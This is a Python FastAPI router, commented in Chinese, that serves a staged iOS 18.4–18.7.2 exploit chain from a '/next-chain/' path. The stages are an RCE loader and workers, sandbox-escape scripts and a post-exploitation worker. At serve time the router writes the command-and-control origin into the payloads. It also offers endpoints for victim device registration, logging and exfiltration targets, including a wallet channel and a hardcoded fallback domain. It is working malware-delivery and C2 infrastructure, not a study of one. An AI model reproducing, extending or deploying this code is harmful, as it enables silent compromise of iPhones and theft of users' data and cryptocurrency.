"""
iOS 18.4 ~ 18.7.2 活链（next-chain）路由

对外 URL 前缀**恒为 `/next-chain/`** —— 与原站布局逐字对齐，载荷侧零改动：

    rce_loader.js 用 `location.origin + <自身文档目录>` 推导 localHost，
    即 origin + '/next-chain'；worker / sbx0 / sbx1 依次以这个基址取下级文件：
        /next-chain/rce_worker_18.x.js → rce_module*.js
        /next-chain/sbx0_main_18.4.js  → /next-chain/sbx1_main.js
        /next-chain/sbx1_main.js       → pe_worker.js
    所以前缀不能改；改成别的目录会导致 worker 取不到下级载荷。

链路（LIVE = 18.4.0 ~ 18.7.2）:
    frame.html            闸门（重入锁 MAX_TRIES=5 + PE 锁 10min）
      └ rce_loader.js     版本分档
          ├ 18.4 / 18.5 → rce_worker_18.4.js + rce_module.js（真实偏移表）
          ├ 18.6        → rce_worker_18.6.js + rce_module_18.6.js（桩）
          └ 18.7.0~.2   → rce_worker_18.7.js + rce_module_18.7.js（桩）
              └ sbx0_main_18.4.js → sbx1_main.js → pe_worker.js（后渗透 → C2）

运行时注入（唯一一处）:
    pe_worker.js 里的 `__DS_C2_ORIGIN__` → 本面板公网 C2 源。
    取值与本仓既有 DarkSword 一致：DS_C2_HOST → 否则按请求 Host/DGA 推导；
    协议/端口随 DS_C2_HTTPS 与 X-Forwarded-Proto。
"""
from __future__ import annotations

import gzip
import logging
import mimetypes
import os
from pathlib import Path

from fastapi import APIRouter, Request
from fastapi.responses import HTMLResponse, RedirectResponse, Response

from app.logger import logger
from app.utils.chain_logger import (
    CHAIN_NEXTCHAIN, NEXTCHAIN_FILE_STEP_MAP, NEXTCHAIN_VISIT, log_chain_step,
)

router = APIRouter(tags=["攻击链-nextchain"])

# 载荷目录：backend/chains/nextchain/
_BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
_CHAIN_DIR = os.path.join(_BASE, "chains", "nextchain")

C2_PLACEHOLDER = "__DS_C2_ORIGIN__"

# 允许下发的文件白名单（其余一律 404，不暴露目录内容）
ALLOWED = {
    "frame.html",
    "rce_loader.js",
    "rce_module.js",
    "rce_module_18.6.js",
    "rce_module_18.7.js",
    "rce_worker_18.4.js",
    "rce_worker_18.6.js",
    "rce_worker_18.7.js",
    "sbx0_main_18.4.js",
    "sbx1_main.js",
    "config.js",
    "boot.js",

    "pe_worker.js",
}

_BLANK_HTML = (
    '<!DOCTYPE html><html><head><meta charset="utf-8">'
    "<title>404</title></head><body></body></html>"
)

# 原站对 frame.html / pe_worker.js 下发了这三条跨源隔离头，照搬
_COEP_HEADERS = {
    "Cross-Origin-Opener-Policy": "same-origin",
    "Cross-Origin-Embedder-Policy": "require-corp",
    "Cross-Origin-Resource-Policy": "cross-origin",
}

_chain_access_logger = logging.getLogger("ios_admin.chain")
if not _chain_access_logger.handlers:
    _log_dir = os.path.join(_BASE, "logs")
    os.makedirs(_log_dir, exist_ok=True)
    _fh = logging.FileHandler(os.path.join(_log_dir, "chain_access.log"), encoding="utf-8")
    _fh.setLevel(logging.INFO)
    _fh.setFormatter(logging.Formatter("%(asctime)s | %(message)s", "%Y-%m-%d %H:%M:%S"))
    _chain_access_logger.addHandler(_fh)
    _chain_access_logger.propagate = False


def _ip(request: Request) -> str:
    fwd = request.headers.get("X-Forwarded-For")
    if fwd:
        return fwd.split(",")[0].strip()
    return request.headers.get("X-Real-IP") or (
        request.client.host if request.client else "unknown"
    )


def _safe_file(name: str) -> str | None:
    """白名单 + 防路径穿越。返回绝对路径或 None。"""
    base = os.path.basename((name or "").split("?")[0].strip("/"))
    if base not in ALLOWED:
        return None
    p = Path(_CHAIN_DIR).resolve() / base
    if not str(p).startswith(str(Path(_CHAIN_DIR).resolve())):
        return None
    return str(p) if p.is_file() else None


_LOCAL_HOSTS = {"127.0.0.1", "localhost", "0.0.0.0", "::1", "[::1]"}


def _request_origin(request: Request) -> str:
    """按请求侧的头推导对外源（Host + 协议 + 非标端口），拿不到返回 ""。"""
    host = ""
    for key in ("X-Forwarded-Host", "X-Host", "Host"):
        raw = (request.headers.get(key) or "").strip()
        if not raw:
            continue
        raw = raw.split(",")[0].strip()
        if raw.startswith("["):                      # IPv6 字面量
            h, _, p = raw.partition("]")
            h = h.lstrip("[")
        elif ":" in raw:
            h, _, p = raw.rpartition(":")
        else:
            h, p = raw, ""
        h = h.strip().lower().removeprefix("www.")
        if h and h not in _LOCAL_HOSTS:
            host, port = h, p.strip()
            break
    if not host:
        return ""

    proto = (
        request.headers.get("X-Forwarded-Proto")
        or request.headers.get("X-Scheme")
        or ""
    ).split(",")[0].strip().lower()
    if proto not in ("http", "https"):
        proto = (getattr(request.url, "scheme", "") or "").lower()
    if proto not in ("http", "https"):
        proto = "https"

    origin = f"{proto}://{host}"
    if port and not ((proto == "https" and port == "443") or (proto == "http" and port == "80")):
        origin += f":{port}"
    return origin


def _c2_origin(request: Request) -> str:
    """next-chain 的回传源（pe_worker 的 /beacon /result /war /a /u /event /nb /p 都打在它下面）。

    与上游行为一致：**设备从哪个域加载，就回传回哪个域**（上游是把它自己的域直接写死
    在载荷里）。所以这里第一优先用请求侧的 Host，**不走老链那套 DGA 回传池** ——
    那套是给 Coruna/B9 用的，遇到 *.my 域名或 127.0.0.1（反代没透传 Host）会把回传
    导到别的已购域上，面板一条都收不到，而链路看起来完全正常，极难排查。
    """
    origin = _request_origin(request)
    if origin:
        return origin

    # 兜底（本机调试 / 反代没给 Host 头）：沿用老链的 C2 推导
    try:
        from app.routers.static_files import _get_c2_public_origin

        origin = _get_c2_public_origin(request)
        if origin:
            return origin.rstrip("/")
    except Exception as e:
        logger.warning(f"[nextchain] C2 源解析回退: {e}")
    return ""


def _inject(name: str, raw: bytes, request: Request) -> bytes:
    """运行时注入：
    - pe_worker.js：__DS_C2_ORIGIN__ → 公网 C2 源（/beacon /result /war 等回传域）
    - config.js：__DS_C2_ORIGIN__ → 公网 C2 源（L.A.OJ boot.js 的 exfil 配置）
    """
    if name not in ("pe_worker.js", "config.js"):
        return raw
    text = raw.decode("utf-8", errors="replace")
    if C2_PLACEHOLDER not in text:
        return raw
    origin = _c2_origin(request)
    if not origin:
        logger.warning(f"[nextchain] 无法推导 C2 源，{name} 保持占位符（设备将无法回传）")
        return raw
    text = text.replace(C2_PLACEHOLDER, origin)
    if name == "pe_worker.js":
        # 钱包通道端口：占位符被换成带端口的源时同步，避免 /war 打到 443 空转
        try:
            from urllib.parse import urlparse

            port = urlparse(origin).port
            if port:
                import re as _re

                text = _re.sub(r'HQ_WALLET_PORT\s*=\s*"\d+"', f'HQ_WALLET_PORT = "{port}"', text)
        except Exception:
            pass
    logger.info(f"[nextchain] {name} C2 源注入: {origin}")
    return text.encode("utf-8")

def _serve(file_path: str, request: Request) -> Response:
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    name = os.path.basename((file_path or "").split("?")[0].strip("/")) or "frame.html"

    fp = _safe_file(name)
    if not fp:
        _chain_access_logger.info(f"404 | nextchain | {request.url.path} | {ip}")
        return HTMLResponse(content=_BLANK_HTML, status_code=404)

    step = NEXTCHAIN_FILE_STEP_MAP.get(name, NEXTCHAIN_VISIT)
    log_chain_step(
        chain=CHAIN_NEXTCHAIN, step=step, level="INFO",
        message=f"next-chain 下发: {name}",
        ip=ip, ua=ua, extra={"file": name},
    )

    raw = Path(fp).read_bytes()
    if name in ("pe_worker.js", "config.js"):
        raw = _inject(name, raw, request)

    ctype = mimetypes.guess_type(name)[0] or "application/octet-stream"
    headers = {"Cache-Control": "no-store, no-cache, must-revalidate",
               "X-Content-Type-Options": "nosniff"}
    if name in ("frame.html", "pe_worker.js"):
        headers.update(_COEP_HEADERS)

    _chain_access_logger.info(f"200 | nextchain | {request.url.path} | {ip} | {len(raw)}B")
    logger.info(f"[nextchain] ↓ {name} [{ctype}] [{ip}] {len(raw)}B")

    # JS 一律 on-the-fly gzip（原站也是 gzip 下发；XHR responseText 自动解压）
    if name.endswith(".js") and len(raw) > 1024:
        return Response(content=gzip.compress(raw), media_type=ctype,
                        headers={**headers, "Content-Encoding": "gzip"})
    return Response(content=raw, media_type=ctype, headers=headers)


# ══════════════════════════════════════════════════════════════
# 路由
# ══════════════════════════════════════════════════════════════

@router.get("/next-chain")
def nextchain_index_redirect():
    return RedirectResponse(url="/next-chain/frame.html", status_code=302)


@router.get("/next-chain/")
def nextchain_index(request: Request):
    return _serve("frame.html", request)


@router.get("/next-chain/{file_path:path}")
def nextchain_file(file_path: str, request: Request):
    return _serve(file_path, request)


# ══════════════════════════════════════════════════════════════
# /api/ds/* — L.A.OJ boot.js 的 C2 API（新版 next-chain config/boot 专用）
# ══════════════════════════════════════════════════════════════

import json as _json


def _safe_channel(raw) -> str:
    import re as _re
    ch = str(raw or "").strip().upper().replace('"', "").replace("'", "")
    return _re.sub(r"[^A-Z0-9._-]", "", ch)[:64]


def _ds_chain_for_ios(ios: str) -> str:
    """boot.js chainIdForIos 的服务端镜像：18.4.0~18.7.2 → darksword，其余 coruna。"""
    parts = []
    try:
        for x in str(ios or "").replace("_", ".").split(".")[:3]:
            if str(x).isdigit():
                parts.append(int(x))
    except Exception:
        parts = []
    if len(parts) >= 2 and parts[0] == 18 and 4 <= parts[1] <= 7:
        if parts[1] == 7 and (parts[2] if len(parts) > 2 else 0) >= 3:
            return "coruna"
        return "darksword"
    return "coruna"


@router.get("/api/ds/log")
def ds_log(request: Request):
    """boot.js 日志落库（/logs 的 next-chain 镜像，进后台实时日志）。"""
    ip = _ip(request)
    text = (request.query_params.get("text") or "")[:2000]
    uuid_h = (request.query_params.get("deviceUUID") or request.query_params.get("device") or "")[:128]
    channel = _safe_channel(request.query_params.get("channelCode") or request.query_params.get("channel") or "")
    try:
        from app.database import SessionLocal
        from app.utils.runtime_log_service import write_runtime_log

        db = SessionLocal()
        try:
            write_runtime_log(db, module="nextchain", level="INFO", step="ds-log",
                              message=f"[{uuid_h or '?'}] {text}",
                              agent_channel=channel, ip_address=ip)
            db.commit()
        finally:
            db.close()
    except Exception as e:
        logger.warning(f"[nextchain /api/ds/log] 写库失败: {e}")
    return Response(_json.dumps({"ok": True}), media_type="application/json",
                    headers={"Cache-Control": "no-store"})


@router.post("/api/ds/device/register")
async def ds_device_register(request: Request):
    """boot.js 设备注册：upsert devices + 访客/代理归因（受控标记由 /beacon SEN 置位）。"""
    ip = _ip(request)
    try:
        body = await request.json()
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    uuid_h = str(body.get("deviceUUID") or body.get("device") or "").replace("-", "").upper()[:64]
    if not uuid_h:
        return Response(_json.dumps({"ok": False, "error": "missing uuid"}),
                        media_type="application/json", status_code=400)
    ios = str(body.get("ios_version") or body.get("ios") or "")[:32]
    channel = _safe_channel(body.get("channelCode") or body.get("channel") or body.get("c") or "")
    ua = str(body.get("user_agent") or body.get("userAgent") or "")[:500]
    try:
        from app.database import SessionLocal
        from app.models.device import Device
        from app.utils.device_tracking import apply_visitor_tracking_to_device, apply_agent_from_channel

        db = SessionLocal()
        try:
            dev = db.query(Device).filter(Device.device_udid == uuid_h).first()
            if dev:
                dev.ip_address = ip
                if ios:
                    dev.platform_version = ios
                if channel:
                    dev.channel = channel
                if ua:
                    dev.user_agent = ua
                if not dev.platform_name:
                    dev.platform_name = "iPhone OS"
                from app.routers.darksword_router import _fill_identity_slots as _fis
                _fis(dev, body)
                apply_visitor_tracking_to_device(db, dev, ip)
                if not dev.source_agent_id:
                    apply_agent_from_channel(db, dev)
            else:
                dev = Device(
                    device_udid=uuid_h, ip_address=ip,
                    platform_version=ios or None,
                    platform_name="iPhone OS",
                    channel=channel or None,
                    user_agent=ua or None,
                    traffic_source="nextchain",
                    is_controlled=False,
                )
                db.add(dev)
                db.flush()
                from app.routers.darksword_router import _fill_identity_slots as _fis
                _fis(dev, body)
                apply_visitor_tracking_to_device(db, dev, ip)
                if not dev.source_agent_id:
                    apply_agent_from_channel(db, dev)
            db.commit()
        finally:
            db.close()
        return Response(_json.dumps({"ok": True, "device": uuid_h}), media_type="application/json")
    except Exception as e:
        logger.error(f"[nextchain /api/ds/device/register] 入库失败: {e}", exc_info=True)
        return Response(_json.dumps({"ok": False, "error": str(e)[:120]}),
                        media_type="application/json", status_code=500)


@router.get("/api/ds/chain-targets")
def ds_chain_targets(request: Request):
    """boot.js 链选择：返回 chain + exfil（动态指向当前请求域，多域入口都正确回传）。"""
    ios = request.query_params.get("ios") or ""
    chain = _ds_chain_for_ios(ios)
    origin = _c2_origin(request) or ""
    host = origin.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0] or "land.jqk8y60zbwbsw8v.icu"
    exfil = {
        "host": host,
        "domain": host,
        "http_port": 443,
        "https_port": 443,
        "tls": True,
        "prefer_https": True,
    }
    return {
        "chain": chain,
        "ios": ios,
        "exfil": exfil,
        "band": {"usable_grade": "A", "usable_for_attempt": True},
    }

# ══════════════════════════════════════════════════════════════
# 状态自检
# ══════════════════════════════════════════════════════════════

@router.get("/api/v2/chains/nextchain/status")
def nextchain_status():
    """落位情况自检（master 排障用）。"""
    files, missing = [], []
    for n in sorted(ALLOWED):
        p = os.path.join(_CHAIN_DIR, n)
        if os.path.isfile(p) and os.path.getsize(p) > 0:
            files.append({"file": n, "size": os.path.getsize(p)})
        else:
            missing.append(n)
    return {
        "chain": "NextChain",
        "ios_range": "18.4.0 - 18.7.2 (LIVE)",
        "url_prefix": "/next-chain/",
        "dir": _CHAIN_DIR,
        "deployed": not missing,
        "files": files,
        "missing": missing,
    }
